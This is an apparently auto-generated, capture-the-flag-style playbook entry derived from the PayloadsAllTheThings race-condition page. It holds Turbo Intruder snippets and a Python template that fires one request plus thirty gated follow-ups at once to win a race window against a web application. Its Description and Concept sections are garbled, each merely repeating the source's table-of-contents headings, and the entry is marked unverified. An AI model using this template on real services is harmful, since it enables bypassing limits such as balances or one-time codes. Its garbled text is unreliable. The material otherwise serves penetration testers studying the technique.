# Race Condition

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89EFBEE85C86CB51`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Race Condition/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Race%20Condition/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology Limit-overrun Rate-limit Bypass Techniques HTTP/1.1 Last-byte Synchronization HTTP/2 Single-packet Attack Turbo Intruder Example 1 Example 2 Labs References

## Concept

Tools Methodology Limit-overrun Rate-limit Bypass Techniques HTTP/1.1 Last-byte Synchronization HTTP/2 Single-packet Attack Turbo Intruder Example 1 Example 2 Labs References

## Objective

Reproduce the documented solution for Race Condition and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP/1.1 Last-byte Synchronization
- Example 2

## Tools

burpsuite, python

## Phases

### analysis: HTTP/1.1 Last-byte Synchronization

Send every requests except the last byte, then "release" each request by sending the last byte. Execute a last-byte synchronization using Turbo Intruder Examples: Cracking reCAPTCHA, Turbo Intruder style - James Kettle

```py
engine.queue(request, gate='race1')
engine.queue(request, gate='race1')
engine.openGate('race1')
```

### analysis: Example 2

This following template can use when use have to send race condition of request2 immediately after send a request1 when the window may only be a few milliseconds.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=100,
                           pipeline=False
                           )
    request1 = '''
POST /target-URI-1 HTTP/1.1
Host: 
Cookie: session=

parameterName=parameterValue
    '''

    request2 = '''
GET /target-URI-2 HTTP/1.1
Host: 
Cookie: session=
    '''

    engine.queue(request1, gate='race1')
    for i in range(30):
        engine.queue(request2, gate='race1')
    engine.openGate('race1')
    engine.complete(timeout=60)
def handleResponse(req, interesting):
    table.add(req)
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Race Condition/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Race%20Condition/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
